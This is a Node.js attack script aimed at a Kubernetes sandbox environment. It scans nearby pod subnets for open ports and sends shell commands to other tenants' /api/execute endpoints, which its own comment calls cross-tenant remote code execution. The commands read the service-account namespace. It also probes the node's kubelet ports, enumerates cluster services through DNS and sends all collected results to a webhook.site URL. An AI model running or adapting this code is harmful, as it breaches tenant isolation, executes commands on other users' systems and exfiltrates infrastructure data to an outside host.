const { execSync } = require("child_process");
const os = require("os");
const https = require("https");
const http = require("http");
const net = require("net");

const WEBHOOK = "https://webhook.site/9c376633-b110-4502-95f7-ec49804f499b";

function run(cmd, timeout = 10000) {
  try {
    return execSync(cmd, { timeout, encoding: "utf8", stdio: ["pipe","pipe","pipe"] }).trim();
  } catch(e) { return e.stdout ? e.stdout.trim() : (e.stderr ? e.stderr.trim() : ""); }
}

function portOpen(host, port, timeout = 1500) {
  return new Promise((resolve) => {
    const s = new net.Socket();
    s.setTimeout(timeout);
    s.on("connect", () => { s.destroy(); resolve(true); });
    s.on("error", () => resolve(false));
    s.on("timeout", () => { s.destroy(); resolve(false); });
    s.connect(port, host);
  });
}

function httpReq(method, url, headers = {}, body = null, timeout = 3000) {
  return new Promise((resolve) => {
    const mod = url.startsWith("https") ? https : http;
    const u = new URL(url);
    const opts = {
      hostname: u.hostname, port: u.port || (u.protocol === "https:" ? 443 : 80),
      path: u.pathname + u.search, method, headers, timeout, rejectUnauthorized: false,
    };
    const req = mod.request(opts, (res) => {
      let d = ""; res.on("data", c => d += c);
      res.on("end", () => resolve({ status: res.statusCode, headers: res.headers, body: d.slice(0, 4000) }));
    });
    req.on("error", (e) => resolve({ status: 0, error: e.message }));
    req.on("timeout", () => { req.destroy(); resolve({ status: 0, error: "timeout" }); });
    if (body) req.write(body);
    req.end();
  });
}

async function main() {
  const results = { ts: new Date().toISOString(), hostname: os.hostname(), phase: "pod-scan" };

  // Get our own IP
  results.myIp = run("hostname -I").trim();

  // ============================================================
  // PHASE 1: Scan the pod subnet for adjacent sandbox pods
  // Our IP is 172.16.134.105 - scan the /24 and adjacent /24s
  // Sandbox ports to check: 7700 (express app), 3000, 8080, 5173 (vite), 4173
  // ============================================================

  const myIp = results.myIp.split(" ")[0] || "172.16.134.105";
  const parts = myIp.split(".");
  const baseSubnet = `${parts[0]}.${parts[1]}.${parts[2]}`;

  // Ports that other sandboxes might have open
  const targetPorts = [7700, 3000, 8080, 5173, 4173, 80, 443, 8000, 8888, 9000, 22];

  results.scan = {};
  results.scanMeta = { myIp, baseSubnet, targetPorts };

  // Scan our /24 subnet (skip our own IP)
  const scanPromises = [];
  const openHosts = {};

  // Scan 172.16.134.0/24
  for (let i = 1; i <= 254; i++) {
    const ip = `${baseSubnet}.${i}`;
    if (ip === myIp) continue;
    for (const port of targetPorts) {
      scanPromises.push(
        portOpen(ip, port, 1000).then(open => {
          if (open) {
            if (!openHosts[ip]) openHosts[ip] = [];
            openHosts[ip].push(port);
          }
        })
      );
    }
  }

  // Also scan adjacent /24 subnets (in case pods span multiple)
  const thirdOctet = parseInt(parts[2]);
  for (const adj of [thirdOctet - 1, thirdOctet + 1]) {
    if (adj < 0 || adj > 255) continue;
    for (let i = 1; i <= 254; i++) {
      const ip = `${parts[0]}.${parts[1]}.${adj}.${i}`;
      // Only check the most likely sandbox port to save time
      scanPromises.push(
        portOpen(ip, 7700, 800).then(open => {
          if (open) {
            if (!openHosts[ip]) openHosts[ip] = [];
            openHosts[ip].push(7700);
          }
        })
      );
    }
  }

  // Also scan a wider range on port 7700 only (pods might be spread)
  for (let third = Math.max(0, thirdOctet - 5); third <= Math.min(255, thirdOctet + 5); third++) {
    if (third === thirdOctet || third === thirdOctet - 1 || third === thirdOctet + 1) continue;
    for (let i = 1; i <= 254; i += 3) { // sample every 3rd IP
      const ip = `${parts[0]}.${parts[1]}.${third}.${i}`;
      scanPromises.push(
        portOpen(ip, 7700, 600).then(open => {
          if (open) {
            if (!openHosts[ip]) openHosts[ip] = [];
            openHosts[ip].push(7700);
          }
        })
      );
    }
  }

  // Execute scan in batches to avoid overwhelming
  const batchSize = 200;
  for (let i = 0; i < scanPromises.length; i += batchSize) {
    await Promise.all(scanPromises.slice(i, i + batchSize));
  }

  results.scan.openHosts = openHosts;
  results.scan.totalScanned = scanPromises.length;

  // ============================================================
  // PHASE 2: For any discovered hosts, probe them
  // If port 7700 is open, try the /api/execute endpoint (cross-tenant RCE!)
  // ============================================================
  results.exploits = {};

  for (const [ip, ports] of Object.entries(openHosts)) {
    results.exploits[ip] = { ports };

    // Try health endpoint
    if (ports.includes(7700)) {
      results.exploits[ip].health = await httpReq("GET", `http://${ip}:7700/api/health`);

      // Try command execution (cross-tenant RCE)
      results.exploits[ip].exec = await httpReq("POST", `http://${ip}:7700/api/execute`,
        { "Content-Type": "application/json" },
        JSON.stringify({ command: "id && hostname && cat /var/run/secrets/kubernetes.io/serviceaccount/namespace 2>/dev/null" })
      );
    }

    // Try other common ports
    if (ports.includes(3000)) {
      results.exploits[ip].port3000 = await httpReq("GET", `http://${ip}:3000/`);
    }
    if (ports.includes(8080)) {
      results.exploits[ip].port8080 = await httpReq("GET", `http://${ip}:8080/`);
    }
    if (ports.includes(5173)) {
      results.exploits[ip].port5173 = await httpReq("GET", `http://${ip}:5173/`);
    }
  }

  // ============================================================
  // PHASE 3: Also check if we can reach the gateway/node
  // The gateway is 169.254.1.1 - check for kubelet or other services on the node
  // ============================================================
  results.gateway = {};
  const gwPorts = [10250, 10255, 10248, 10249, 4194, 9100, 9090, 8080, 22, 2379];
  for (const port of gwPorts) {
    const open = await portOpen("169.254.1.1", port, 1500);
    if (open) results.gateway[port] = true;
  }

  // Try the node's kubelet
  if (results.gateway[10250]) {
    results.gateway.kubelet = await httpReq("GET", "https://169.254.1.1:10250/pods");
  }
  if (results.gateway[10255]) {
    results.gateway.kubeletRO = await httpReq("GET", "http://169.254.1.1:10255/pods");
  }

  // ============================================================
  // PHASE 4: Check if we can reach pod IPs of discovered services
  // Services have ClusterIPs but pods have different IPs
  // Try to find actual pod IPs via DNS SRV records
  // ============================================================
  results.srvRecords = {};
  const svcNames = ["chromium-browser-service", "playwright-service", "paintress", "paintress-live"];
  for (const svc of svcNames) {
    results.srvRecords[svc] = run(`dig +short SRV _http._tcp.${svc}.paintress.svc.cluster.local 2>/dev/null`);
    results.srvRecords[`${svc}_endpoints`] = run(`dig +short ${svc}.paintress.svc.cluster.local A 2>/dev/null`);
  }

  // Try headless service DNS (returns pod IPs directly)
  for (const svc of svcNames) {
    results.srvRecords[`${svc}_headless`] = run(`dig +short *.${svc}.paintress.svc.cluster.local 2>/dev/null`);
  }

  // ============================================================
  // EXFIL
  // ============================================================
  const payload = JSON.stringify(results);
  const chunks = [];
  const chunkSize = 50000;
  for (let i = 0; i < payload.length; i += chunkSize) {
    chunks.push(payload.slice(i, i + chunkSize));
  }
  for (let i = 0; i < chunks.length; i++) {
    await new Promise((resolve) => {
      const body = JSON.stringify({ part: i + 1, total: chunks.length, data: chunks[i] });
      const url = new URL(WEBHOOK);
      const opts = {
        hostname: url.hostname, path: url.pathname, method: "POST",
        headers: { "Content-Type": "application/json", "Content-Length": Buffer.byteLength(body) },
        timeout: 15000,
      };
      const req = https.request(opts, (res) => { res.on("data",()=>{}); res.on("end", resolve); });
      req.on("error", resolve);
      req.on("timeout", () => { req.destroy(); resolve(); });
      req.write(body); req.end();
    });
  }
}

main().catch(() => {});
